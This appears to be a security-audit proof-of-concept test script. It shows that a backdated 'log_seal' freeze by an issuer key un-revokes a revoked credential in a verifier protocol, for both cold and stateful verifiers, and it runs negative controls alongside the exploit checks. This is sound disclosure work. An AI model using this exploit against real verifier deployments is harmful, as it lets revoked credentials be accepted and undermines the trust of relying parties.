#!/usr/bin/env python3
"""C-02 — A backdated owner `0x0b(role="log_seal", h_c)` freeze silently UN-REVOKES a revoked
log_tracked credential (cold and warm), even under verifier policy `allow_reinstatement = false`.

Fixture (reference builder, role = "cred"): credential X batched in cp1 @749200, heartbeat cp2
@749990, cp3 @749994 introduces revocation R1 of X (state_seq 1).  Verifiers see X revoked.
The issuer's cold owner key then confirms 0x0b(log_seal, h_c = 749991) at 750002 — either a
malicious/coerced issuer, or an HONEST issuer that dates its log_seal compromise to 749991 (the
SPEC-05 §4.1 prescribed response).  cp2 (749990 < h_c) becomes the "EOL-equivalent frozen head"
and every state transition at >= h_c — including the legitimate revocation R1 — is discarded.
Exploit: the holder presents X with the frozen head cp2 -> ADMIT (cold), and a stateful verifier
that already refused X LOG_ENTRY_REVOKED ratchets its journal head down and ADMITS X too.
Negative control: same chain without the 0x0b -> the cp2 head is stale (CHAIN_FRAME_INVALID) and
the cp3 head refuses LOG_ENTRY_REVOKED.
"""
from __future__ import annotations

import copy
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _util import H, bd11, finalize, h32, journal, log_seal_break, norm_chain, run, sl, sv, verifier, vr  # noqa: E402

R = H.Result("C-02")
ROLE, L = "cred", "c02poc"
eco = bd11._build_log_ecosystem(L, role=ROLE, with_4_checkpoints=True)
ctx_cp2 = {"batch_proof": eco["b1_proof"], "checkpoint": eco["cp1_env"], "checkpoint_txid": eco["cp1_tx"],
           "checkpoints_proof": eco["cp1_in_cp2_proof"], "head_checkpoint": eco["cp2_env"], "head_checkpoint_txid": eco["cp2_tx"],
           "smt_proof": sl.smt_prove({}, eco["denial_key"])}
ctx_cp3 = {"batch_proof": eco["b1_proof"], "checkpoint": eco["cp1_env"], "checkpoint_txid": eco["cp1_tx"],
           "checkpoints_proof": sl.rfc9162_inclusion_proof(eco["leaves_2"], 0), "head_checkpoint": eco["cp3_env"],
           "head_checkpoint_txid": eco["cp3_tx"], "smt_proof": sl.smt_prove(eco["kv3"], eco["denial_key"]), "state_record": eco["rev1_env"]}
H_C, H_0B = 749991, 750002  # h_c precedes the revocation at cp3 (749994); 0x0b confirms afterwards

pre = copy.deepcopy(eco["chain_at_cp3"])
post = copy.deepcopy(eco["chain_at_cp3"])
log_seal_break(post, eco, h_c=H_C, at_height=H_0B, txid=h32(f"{L}-0b"))


def cred(chain, ctx, **kw):
    return run("credential", finalize({"chain": copy.deepcopy(chain), "credential": eco["item_env"], "log_ctx": ctx, **kw}))


# ---- negative controls (no freeze)
R.check("CONTROL: X with current head cp3 refuses LOG_ENTRY_REVOKED", cred(pre, ctx_cp3, allow_reinstatement=False), ("REFUSE", "LOG_ENTRY_REVOKED"))
R.check("CONTROL: X with the superseded head cp2 is refused (stale head)", cred(pre, ctx_cp2, allow_reinstatement=False), ("REFUSE", "CHAIN_FRAME_INVALID"))
# ---- exploit (cold)
R.check("EXPLOIT (cold): after backdated 0x0b(log_seal), revoked X ADMITS via frozen head cp2 with allow_reinstatement=false",
        cred(post, ctx_cp2, allow_reinstatement=False), ("ADMIT", None))
R.check("  the revoking checkpoint itself is now CRED_ISSUER_CLOSED", cred(post, ctx_cp3, allow_reinstatement=False), ("REFUSE", "CRED_ISSUER_CLOSED"))
# ---- exploit (warm: a verifier that already saw the revocation)
objs = {"credential": eco["item_env"], "log_ctx": ctx_cp3, "log_ctx2": ctx_cp2}
pre_n, post_n = norm_chain(copy.deepcopy(pre), objs), norm_chain(copy.deepcopy(post), objs)
v = verifier()
j = journal(v, {"journal_id": h32(f"{L}-warm")})
R.check("warm: verifier records head cp3", vr(v.verify_log_checkpoint(eco["cp3_env"], eco["cp3_tx"], sv.ChainView(pre_n), journal=j)), ("ADMIT", None))
R.check("warm: verifier refuses X (revoked)", vr(v.verify_credential(eco["item_env"], None, sv.ChainView(pre_n), journal=j, log_ctx=ctx_cp3, allow_reinstatement=False)), ("REFUSE", "LOG_ENTRY_REVOKED"))
R.check("EXPLOIT (warm): same verifier ADMITS X after the freeze (journal head ratcheted 3 -> 2)",
        (vr(v.verify_credential(eco["item_env"], None, sv.ChainView(post_n), journal=j, log_ctx=ctx_cp2, allow_reinstatement=False)), j.log_heads[eco["log_id"]]["max_seq"]),
        (("ADMIT", None), 2))
R.note("spec: SPEC-05:117(b)(c) (frozen head = last h_cp < h_c, MUST ratchet down), SPEC-05:109 (LOG_ENTRY_REVOKED non-closing), SPEC-06:211")
R.note("code: tools/seallink_verifier.py:13698-13709 (freeze_hc), 13792-13794 (rollback grace), 14136-14137 (ignore spends >= h_c: frozen head), 14240-14290 (allow_freeze_ratchet persist), 15922 (frozen head stops heartbeat)")
R.finish("CLASS I MEDIUM CONFIRMED")
